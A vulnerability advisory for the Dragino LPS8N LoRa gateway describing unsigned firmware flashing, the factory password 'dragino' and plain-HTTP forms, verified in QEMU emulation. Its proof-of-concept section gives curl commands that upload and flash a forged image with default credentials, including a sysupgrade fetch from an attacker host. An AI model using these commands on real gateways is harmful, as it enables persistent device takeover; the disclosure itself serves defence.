# Dragino LPS8N — Firmware images are flashed without any signature check, and the flash page accepts the factory-default `root`/`dragino` password over plain HTTP

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); CWE-798 (Use of Hard-coded Credentials); CWE-319 (Cleartext Transmission of Information); CWE-352 (Cross-Site Request Forgery) |
| CVSS 3.1 | 8.8 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` with factory credentials (6.8 `AV:A/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` once the passwords were changed) |
| Affected firmware | `dragino-LBT--v5.4.1723705773-squashfs-sysupgrade.bin` (Dragino-v2 LBT-5.4.1723705773, OpenWrt 18.06-SNAPSHOT r21-f877a43, ar71xx/generic) |
| SHA-256 | `6d4ab02b6a522e83c745edf8a547c637e8c59d493916820bfc7500a710cf2cea` |
| Vendor | Dragino |
| Firmware ID | B04-07 |
| Report date | 2026-12-29 |

## CVE Submission Summary

Dragino LPS8N firmware LBT-5.4.1723705773 flashes firmware images without any signature or integrity verification, checking only the two-byte uImage magic (`27 05`) and an optional metadata trailer that fails open. Combined with factory-default credentials (`root`/`dragino` and `admin`/`dragino`), plain-HTTP Basic authentication on `/cgi-bin`, and token-less forms, an attacker on the adjacent network can re-flash the gateway with an arbitrary image. Full-system QEMU testing confirmed that the unmodified vendor web UI and `sysupgrade` accepted and wrote a forged image made of random bytes.

- **Affected Product & Firmware:** Dragino LPS8N LoRa gateway, `dragino-LBT--v5.4.1723705773-squashfs-sysupgrade.bin` (LBT-5.4.1723705773, SHA-256 `6d4ab02b6a522e83c745edf8a547c637e8c59d493916820bfc7500a710cf2cea`)
- **Vulnerability Type & CWE:** CWE-347 (Improper Verification of Cryptographic Signature), CWE-798 (Use of Hard-coded Credentials), CWE-319 (Cleartext Transmission of Information), CWE-352 (Cross-Site Request Forgery)
- **Vulnerable Component / Function:** `/sbin/sysupgrade` (`sysupgrade_image_check`), `platform_check_image` (`lib/upgrade/platform.sh`), `fwtool_check_image` (`lib/upgrade/fwtool.sh`), and CGI `/www/cgi-bin/system-firmware.has`
- **Attack Vector & Preconditions:** Adjacent network (LAN Ethernet or factory WiFi AP); HTTP Basic access via factory credentials `root:dragino` / `admin:dragino`, or a sniffed password / CSRF against an administrator (CVSS 3.1: 8.8 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` with factory credentials)
- **Confirmed Impact:** Flashing of an attacker-controlled image leading to persistent root-level compromise of the gateway, interception/manipulation of LoRa traffic and credentials, and potential device bricking

## Summary

The Dragino LPS8N LoRa gateway (firmware LBT-5.4.1723705773) installs firmware images without any
authenticity check: the updater `/sbin/sysupgrade` only tests whether a file starts with the uImage
magic `27 05`, and the second, optional `fwtool` metadata check fails open. The same image ships the
well-known password `dragino` for the UID-0 accounts `root` and `admin`, which also protect the whole
`/cgi-bin` web interface through HTTP Basic authentication on the unencrypted port 80, and the forms
carry no CSRF token. A gateway that still has the factory password can therefore be re-flashed with an
attacker-controlled image — and thus permanently compromised — by anyone on the connected LAN.
This was reproduced in full-system QEMU: a 65,554-byte file made of the magic plus random data passed
the vendor's checks through the real web UI with `root:dragino` and was written by the vendor updater
to the `firmware` partition.

## Vulnerability Details

All paths are inside the SquashFS rootfs of the image (offset `0x160000`).

**1. There is no signature or integrity verification.** `sysupgrade_image_check` is the list of the only two
checks that run before a flash (`sbin/sysupgrade:187`, executed in the loop at `:274-284`):

- `platform_check_image` (`lib/upgrade/platform.sh:133-391`). The board name comes from `ar71xx_board_name`,
  which returns `/tmp/sysinfo/board_name` (`lib/ar71xx.sh:770-777`; `lib/ar71xx.sh:322-323` maps the
  "Dragino v2" machine to `dragino2`), and the "verification" of the dragino2 branch is a comparison of
  the first two bytes of the file (`get_magic_word`, `lib/upgrade/common.sh:95-97`) with `2705`:

![image](image/1.png)

- `fwtool_check_image` (`lib/upgrade/fwtool.sh:5-43`) only compares the `supported_devices` list of an
  optional metadata trailer with the board name. An image without such a trailer is accepted
  (`REQUIRE_IMAGE_METADATA` is never set in the image), and this very vendor image has no trailer
  (the file ends with OpenWrt's `deadc0de` pad followed by `0xff`):

![image](image/2.png)

There is no CRC, hash, version or anti-rollback test for the firmware and no trust anchor anywhere in the
image (`/etc/opkg/keys` and `ucert` are absent; `usign` is only used for opkg packages). Whatever passes
these two checks is written as-is: `platform_do_upgrade` falls through to `default_do_upgrade`
(`lib/upgrade/platform.sh:441-443`), i.e. `get_image "$1" | mtd write - firmware`
(`lib/upgrade/common.sh:218-225`, `PART_NAME=firmware` at `platform.sh:8`). `get_image()`
(`lib/upgrade/common.sh:79-93`) decompresses gzip input first, so a gzipped image whose decompressed
form starts with `27 05` also passes.

**2. The flash page is protected only by the factory password.** `/www/cgi-bin/system-firmware.has` copies
an uploaded file to `/tmp/flash.bin` without looking at it (`:6-15`), merely prints its size, MD5 and
SHA-256 (`:50-54`), and runs the updater when "Proceed" is clicked (`:116-131`, branch taken because
`/lib/upgrade/custom/remoteit/remoteit` exists):

![image](image/3.png)

`uhttpd` serves this page on `0.0.0.0:80` (`etc/config/uhttpd:3-4`; `redirect_https` is commented out at
`:7` and the configured TLS listener is dead because `etc/uhttpd.crt`, `etc/uhttpd.key`, `px5g` and
`openssl` are all missing from the image). Access to `/cgi-bin` is guarded by HTTP Basic against the
system passwords (`etc/config/http.conf:1-2`: `/cgi-bin:root:$p$root`, `/cgi-bin:admin:$p$admin`), and
those are the published defaults:

```
root:$1$MAkVl34c$9eLoDsXqKYYM.jO7wlCeO.:18344:0:99999:7:::      # etc/shadow:1
admin:$1$LUZRGIy6$qVT4EevBLD6tqBeuT/D4P/:18344:0:99999:7:::     # etc/shadow:2  (admin has uid 0, etc/passwd:2)
```

`openssl passwd -1 -salt MAkVl34c dragino` and `-salt LUZRGIy6 dragino` reproduce both hashes. The same
password unlocks SSH (`etc/config/dropbear:2-3`: `PasswordAuth`/`RootPasswordAuth` on), and the factory
WiFi AP uses the hard-coded WPA2 key `dragino+dragino` (`etc/config/wireless:24`).

**3. Related unauthenticated update paths (same missing verification).** `sysupgrade` also fetches an image
from a plain `http://` URL (`sbin/sysupgrade:249-253`); the daily `auto_update` and `opkg-update` cron jobs
(`etc/crontabs/root:14-15`) download configuration, scripts and packages over HTTP as well.

## Proof of Concept

Precondition: network access to the gateway's LAN side (Ethernet or the WiFi AP above). The stock firewall
drops WAN-side input (`etc/config/firewall:20`), so this is a LAN / adjacent-network attack.

```sh
# 1. an attacker-controlled "firmware": only the first two bytes are ever looked at
printf '\x27\x05\x19\x56' > forged.bin && head -c 65536 /dev/urandom >> forged.bin
# 2. upload it through the vendor web UI with the factory password (plain HTTP, no CSRF token)
curl -u root:dragino -F "uploadfile=@forged.bin" -F BUTTON=Upload http://<gateway>/cgi-bin/system-firmware.has
# 3. flash it: the CGI runs  sysupgrade -n -v /tmp/flash.bin
curl -u root:dragino -F BUTTON=Proceed http://<gateway>/cgi-bin/system-firmware.has
# equivalent over SSH (root/dragino):  sysupgrade -n -v forged.bin   or   sysupgrade http://<attacker>/forged.bin
```

The scripts used for the dynamic proof are in `poc/emu/` (`repro.sh` = unpack + boot + PoC; `lab/poc` = guest
side; `run_vm.py` = host side; raw outputs in `poc/emu/logs/`).

## Impact

An attacker on the LAN (or on the factory WiFi AP) who reaches a gateway with the default password — and,
after a password change, anyone who obtains the `root`/`admin` password, sniffs it off the wire, or tricks
the administrator into submitting the token-less form — gains persistent, full control: the device boots
and executes the attacker's image with no check that can stop it. This yields root-level control of the
gateway, its LoRa traffic and its credentials, and a foothold for attacks on the management network
(manipulated firmware can keep the web UI working while adding backdoors, joining botnets or attacking
other hosts). Device bricking is possible as well.

## Suggested Remediation

1. Sign firmware images (e.g. OpenWrt `ucert`/`usign`, Ed25519 or RSA) and make `sysupgrade` refuse
   unsigned images or images with an unknown signer, for every path (web, CLI, URL fetch, provisioning).
2. Do not ship a default password: force a per-device password (or first-login setup), remove it from
   documentation and support pages, and serve the UI over HTTPS only with CSRF tokens on state-changing forms.
3. Fetch updates and packages over TLS from an authenticated server and verify signatures of anything
   `auto_update` / `opkg-update` installs.

## Emulation Verification

The full attack flow was reproduced in full-system QEMU against the unmodified vendor userland and
updater binaries.

- **Target:** big-endian MIPS32 userland (`mipseb`), `qemu-system-mips 10.2.1 -M malta -cpu 24Kf -m 256M
  -accel tcg`, Debian kernel `4.19.0-21-4kc-malta`, and an initramfs containing the **unmodified vendor
  rootfs** (procd, netifd, uhttpd, haserl, `sysupgrade`, `mtd`, and `stage2` are all the vendor's own files).
- **Command:** `bash poc/emu/repro.sh` → `poc/emu/build.py` then `poc/emu/run_vm.py` (full argv in
  `poc/emu/logs/qemu.argv`); HTTP goes through `hostfwd=tcp:127.0.0.1:<port>-10.130.1.1:80`.
- **Environment setup (no vendor file modified):** `/tmp/sysinfo/board_name` set to `dragino2`; a 16 MiB
  RAM-backed MTD device named `firmware` (Debian `phram` at `0x0e000000`, kernel `mem=224M`) for the
  `mtd write` target; an S99 hook re-creating the `/var -> tmp` symlink used by vendor init scripts.

Observed on the live vendor stack (guest serial log, host driver log and dumped partition — all in
`poc/emu/logs/`):

| Step | Action | Result |
|---|---|---|
| 1 | `GET /cgi-bin/home.has`, no credentials | `HTTP/1.1 401 Authorization Required`, `WWW-Authenticate: Basic realm="dragino-"` |
| 2 | `GET /cgi-bin/home.has`, `root:dragino` | `HTTP/1.1 200 OK`, page shows `Firmware: LBT-5.4.1723705773` |
| 3 | `GET /cgi-bin/system-firmware.has`, `root:dragino` | `HTTP/1.1 200 OK` with the upload form and the `Proceed` button |
| 4 | control: `root:wrongpassword` | `HTTP/1.1 401 Authorization Required` |
| 5 | guest: `sysupgrade -n -T /tmp/poc-forged.bin` | `Image metadata not found`, exit code 0 — accepted |
| 6 | control: same file without the magic | `Invalid image type.` / `Image check 'platform_check_image' failed.`, exit code 1 |
| 7 | `POST uploadfile=forged.bin, BUTTON=Upload` | `200 OK`: "You uploaded a file named forged.bin … 65554 bytes long … MD5 1cbcb51410b1a574a44dae494664e951"; guest `md5sum /tmp/flash.bin` identical, `sysupgrade -n -T /tmp/flash.bin` exit 0 |
| 8 | `POST BUTTON=Proceed` | `200 OK` ("Sysupgrade starting now… Image metadata not found … Commencing upgrade. All shell sessions will be closed now."), then the console shows `Performing system upgrade...`, `Unlocking firmware ...`, `Writing from <stdin> to firmware ... [e][w]×17`, `Upgrade completed`, `Rebooting system...`, `reboot: Restarting system` |
| 9 | dump of the "firmware" partition 5.6 s after `Proceed` | first 65,554 bytes identical to `forged.bin` (sha256 `845cd18a…329cc1`), rest of the last erased block `0xff` |

![image](image/4_emulation.png)

![image](image/5_emulation.png)

**Static vs. dynamic:**

| Static claim | Dynamic result |
|---|---|
| `root`/`admin` password is `dragino` (hash guess) | confirmed by `uhttpd` itself: 200 with it, 401 without / with a wrong one |
| only the 2-byte magic is checked for `dragino2` | confirmed: magic + random data → exit 0; no magic → "Invalid image type." |
| image without metadata is accepted | confirmed: "Image metadata not found" followed by success |
| web page hands `/tmp/flash.bin` to `sysupgrade` | confirmed: md5 of `/tmp/flash.bin` = uploaded file, updater reached `mtd write - firmware` |

In a control run without the RAM-backed MTD target, the vendor updater proceeded all the way to the flash
write and failed only at opening the device (`Could not open mtd device: firmware`), confirming that no
check prior to writing rejects the forged image. In the full run above, the guest completed its own
`reboot` call and QEMU exited cleanly after 71.7 s.

## References

- Firmware URL: https://www.dragino.com/downloads/index.php?dir=LoRa_Gateway/LPS8N/Firmware/Release/old_release/LBT--build-v5.4.1723705773-20240815-1514/&file=dragino-LBT--v5.4.1723705773-squashfs-sysupgrade.bin
- Firmware ID: B04-07
- PoC and raw outputs: `poc/emu/`, `poc/emu/logs/`
